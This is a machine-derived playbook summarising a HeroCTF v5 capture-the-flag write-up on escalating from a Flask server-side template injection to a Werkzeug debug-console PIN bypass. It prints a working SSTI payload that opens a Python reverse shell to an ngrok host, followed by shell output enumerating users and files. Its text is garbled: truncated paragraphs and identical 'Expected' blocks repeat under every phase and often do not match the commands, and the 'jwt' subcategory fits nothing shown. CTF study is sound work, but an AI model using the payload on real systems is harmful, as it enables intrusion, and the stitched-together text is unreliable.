# Drink from my Flask#2

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-D8AC1615C7D3B00D`
> Repository: siunam321/CTF-Writeups
> Original path: HeroCTF-v5/System/Drink-from-my-Flask-2/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/HeroCTF-v5/System/Drink-from-my-Flask-2/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `jwt`
**Platform:** HeroCTF V 5
**Difficulty:** 

## Description

25 solves / 475 points Difficulty: Hard Overall difficulty for me (From 1-10 stars): ★★★★★★★★☆☆

## Concept

25 solves / 475 points Difficulty: Hard Overall difficulty for me (From 1-10 stars): ★★★★★★★★☆☆

## Objective

Reproduce the documented solution for Drink from my Flask#2 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Enumeration (command 2)
- Enumeration (command 3)
- Exploitation

## Tools

curl, netcat, python, file, dig

## Phases

### enumeration: Enumeration

Remote Code Execute (RCE) via Server-Side Template Injection (SSTI) payload from "Drink from my Flask#1": (Writeup: https://siunam321.github.io/ctf/HeroCTF-v5/Web/Drink-from-my-Flask-1/) Setup a port forwarding service like Ngrok: Setup a nc listener: Send the reverse shell payload: I'm www-data! Now, let's enumerate the system! System users: System user: flaskdev Let's dig deeper into that user! In that user's home directory, it has flag.txt, reboot_flask.sh. reboot_flask.sh: This script will c

```bash
┌[siunam♥earth]-(~/ctf/HeroCTF-v5/System/Drink-from-my-Flask#2)-[2023.05.13|22:19:07(HKT)]
└> nc -lnvp 4444
listening on [any] 4444 ...
```

**Expected:** ┌[siunam♥earth]-(~/ctf/HeroCTF-v5/System/Drink-from-my-Flask#2)-[2023.05.13|22:13:16(HKT)]
└> ngrok tcp 4444
[...]
Forwarding                    tcp://0.tcp.ap.ngrok.io:15516 -> localhost:4444
[...]
...
┌[siunam♥earth]-(~/ctf/HeroCTF-v5/System/Drink-from-my-Flask#2)-[2023.05.13|22:28:03(HKT)]
└> nc -lnvp 4444
listening on [any] 4444 ...
connect to [127.0.0.1] from (UNKNOWN) [127.0.0.1] 47154
www-data@flask:~/app$ whoami;hostname;id
whoami;hostname;id
www-data
flask
uid=33(www-data) gid=33(www-data) groups=33(www-data)
www-data@flask:~/app$
...
www-data@flask:~/app$ cat /etc/passwd | grep /bin/bash
cat /etc/passwd | grep /bin/bash
root:x:0:0:root:/root:/bin/bash
flaskdev:x:1000:1000:,,,:/home/flaskdev:/bin/bash
www-data@flask:~/app$ ls -lah /home
ls -lah /home
total 12K
drwxr-xr-x 1 root     root     4.0K May 13 03:17 .
drwxr-xr-x 1 root     root     4.0K May 13 14:13 ..
drwxr-xr-x 1 flaskdev flaskdev 4.0K May 13 03:17 flaskdev
...
www-data@flask:~/app$ ls -lah /home/flaskdev/
ls -lah /home/flaskdev/
total 28K
drwxr-xr-x 1 flaskdev flaskdev 4.0K May 13 03:17 .
drwxr-xr-x 1 root     root     4.0K May 13 03:17 ..
lrwxrwxrwx 1 root     root        9 May 13 03:17 .bash_history -> /dev/n

### enumeration: Enumeration (command 2)

Remote Code Execute (RCE) via Server-Side Template Injection (SSTI) payload from "Drink from my Flask#1": (Writeup: https://siunam321.github.io/ctf/HeroCTF-v5/Web/Drink-from-my-Flask-1/) Setup a port forwarding service like Ngrok: Setup a nc listener: Send the reverse shell payload: I'm www-data! Now, let's enumerate the system! System users: System user: flaskdev Let's dig deeper into that user! In that user's home directory, it has flag.txt, reboot_flask.sh. reboot_flask.sh: This script will c

Documented artifact:
\{\{ self._TemplateReference__context.cycler.__init__.__globals__.os.popen(\"python3 -c 'import os,pty,socket;s=socket.socket();s.connect((\\\"0.tcp.ap.ngrok.io\\\",15516));[os.dup2(s.fileno(),f)for f in(0,1,2)];pty.spawn(\\\"/bin/bash\\\")'\").read() \}\}

**Expected:** ┌[siunam♥earth]-(~/ctf/HeroCTF-v5/System/Drink-from-my-Flask#2)-[2023.05.13|22:13:16(HKT)]
└> ngrok tcp 4444
[...]
Forwarding                    tcp://0.tcp.ap.ngrok.io:15516 -> localhost:4444
[...]
...
┌[siunam♥earth]-(~/ctf/HeroCTF-v5/System/Drink-from-my-Flask#2)-[2023.05.13|22:28:03(HKT)]
└> nc -lnvp 4444
listening on [any] 4444 ...
connect to [127.0.0.1] from (UNKNOWN) [127.0.0.1] 47154
www-data@flask:~/app$ whoami;hostname;id
whoami;hostname;id
www-data
flask
uid=33(www-data) gid=33(www-data) groups=33(www-data)
www-data@flask:~/app$
...
www-data@flask:~/app$ cat /etc/passwd | grep /bin/bash
cat /etc/passwd | grep /bin/bash
root:x:0:0:root:/root:/bin/bash
flaskdev:x:1000:1000:,,,:/home/flaskdev:/bin/bash
www-data@flask:~/app$ ls -lah /home
ls -lah /home
total 12K
drwxr-xr-x 1 root     root     4.0K May 13 03:17 .
drwxr-xr-x 1 root     root     4.0K May 13 14:13 ..
drwxr-xr-x 1 flaskdev flaskdev 4.0K May 13 03:17 flaskdev
...
www-data@flask:~/app$ ls -lah /home/flaskdev/
ls -lah /home/flaskdev/
total 28K
drwxr-xr-x 1 flaskdev flaskdev 4.0K May 13 03:17 .
drwxr-xr-x 1 root     root     4.0K May 13 03:17 ..
lrwxrwxrwx 1 root     root        9 May 13 03:17 .bash_history -> /dev/n

### enumeration: Enumeration (command 3)

Remote Code Execute (RCE) via Server-Side Template Injection (SSTI) payload from "Drink from my Flask#1": (Writeup: https://siunam321.github.io/ctf/HeroCTF-v5/Web/Drink-from-my-Flask-1/) Setup a port forwarding service like Ngrok: Setup a nc listener: Send the reverse shell payload: I'm www-data! Now, let's enumerate the system! System users: System user: flaskdev Let's dig deeper into that user! In that user's home directory, it has flag.txt, reboot_flask.sh. reboot_flask.sh: This script will c

```bash
if [ `ps -aux | grep -E ".*/usr/bin/python3 /var/www/dev/app.py" | wc -l` != "2" ]
then
    pkill python3 -U 1000
    /usr/bin/python3 /var/www/dev/app.py # This dev app is not exposed, it's ok to run it as myself
fi
```

**Expected:** ┌[siunam♥earth]-(~/ctf/HeroCTF-v5/System/Drink-from-my-Flask#2)-[2023.05.13|22:13:16(HKT)]
└> ngrok tcp 4444
[...]
Forwarding                    tcp://0.tcp.ap.ngrok.io:15516 -> localhost:4444
[...]
...
┌[siunam♥earth]-(~/ctf/HeroCTF-v5/System/Drink-from-my-Flask#2)-[2023.05.13|22:28:03(HKT)]
└> nc -lnvp 4444
listening on [any] 4444 ...
connect to [127.0.0.1] from (UNKNOWN) [127.0.0.1] 47154
www-data@flask:~/app$ whoami;hostname;id
whoami;hostname;id
www-data
flask
uid=33(www-data) gid=33(www-data) groups=33(www-data)
www-data@flask:~/app$
...
www-data@flask:~/app$ cat /etc/passwd | grep /bin/bash
cat /etc/passwd | grep /bin/bash
root:x:0:0:root:/root:/bin/bash
flaskdev:x:1000:1000:,,,:/home/flaskdev:/bin/bash
www-data@flask:~/app$ ls -lah /home
ls -lah /home
total 12K
drwxr-xr-x 1 root     root     4.0K May 13 03:17 .
drwxr-xr-x 1 root     root     4.0K May 13 14:13 ..
drwxr-xr-x 1 flaskdev flaskdev 4.0K May 13 03:17 flaskdev
...
www-data@flask:~/app$ ls -lah /home/flaskdev/
ls -lah /home/flaskdev/
total 28K
drwxr-xr-x 1 flaskdev flaskdev 4.0K May 13 03:17 .
drwxr-xr-x 1 root     root     4.0K May 13 03:17 ..
lrwxrwxrwx 1 root     root        9 May 13 03:17 .bash_history -> /dev/n

### exploitation: Exploitation

Then, I opened a ticket just to confirm the Werkzeug Debug Console is the right track or not: So, 100% sure it's about Werkzeug Debug Console PIN code bypass... Hmm... Let's read through the generating PIN code source code: Then, around reading through it... /var/www/config/urandom???? That makes a lot more sense why the symlink urandom file exists! The above modifiied private_bits not only getting the MAC address of the machine and machine ID, but also 16 bytes from /var/www/config/urandom! Now

```bash
(remote) www-data@flask:/var/www/app$
(local) pwncat$ download /usr/local/lib/python3.10/dist-packages/werkzeug/debug/__init__.py
```

**Expected:** (remote) www-data@flask:/var/www/app$ cd /var/www/config/
(remote) www-data@flask:/var/www/config$ mv urandom urandom.bak
(remote) www-data@flask:/var/www/config$ vi urandom
(remote) www-data@flask:/var/www/config$ cat urandom
AAAAAAAAAAAAAAAA

### exploitation: Exploitation (command 2)

Then, I opened a ticket just to confirm the Werkzeug Debug Console is the right track or not: So, 100% sure it's about Werkzeug Debug Console PIN code bypass... Hmm... Let's read through the generating PIN code source code: Then, around reading through it... /var/www/config/urandom???? That makes a lot more sense why the symlink urandom file exists! The above modifiied private_bits not only getting the MAC address of the machine and machine ID, but also 16 bytes from /var/www/config/urandom! Now

```python
private_bits = [
        str(uuid.getnode()),
        get_machine_id(),
        open("/var/www/config/urandom", "rb").read(16) # ADDING EXTRA SECURITY TO PREVENT PIN FORGING
    ]
```

**Expected:** (remote) www-data@flask:/var/www/app$ cd /var/www/config/
(remote) www-data@flask:/var/www/config$ mv urandom urandom.bak
(remote) www-data@flask:/var/www/config$ vi urandom
(remote) www-data@flask:/var/www/config$ cat urandom
AAAAAAAAAAAAAAAA

### exploitation: Exploitation (command 3)

Then, I opened a ticket just to confirm the Werkzeug Debug Console is the right track or not: So, 100% sure it's about Werkzeug Debug Console PIN code bypass... Hmm... Let's read through the generating PIN code source code: Then, around reading through it... /var/www/config/urandom???? That makes a lot more sense why the symlink urandom file exists! The above modifiied private_bits not only getting the MAC address of the machine and machine ID, but also 16 bytes from /var/www/config/urandom! Now

```python
private_bits = [
	'2482665383426',# str(uuid.getnode()),  /sys/class/net/ens33/address 
	# Machine Id: /etc/machine-id + /proc/sys/kernel/random/boot_id + /proc/self/cgroup
	'97752bf5a62a4e9588a4aa4ccf85660f',
	'AAAAAAAAAAAAAAAA'
]
```

**Expected:** (remote) www-data@flask:/var/www/app$ cd /var/www/config/
(remote) www-data@flask:/var/www/config$ mv urandom urandom.bak
(remote) www-data@flask:/var/www/config$ vi urandom
(remote) www-data@flask:/var/www/config$ cat urandom
AAAAAAAAAAAAAAAA

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `HeroCTF-v5/System/Drink-from-my-Flask-2/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/HeroCTF-v5/System/Drink-from-my-Flask-2/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
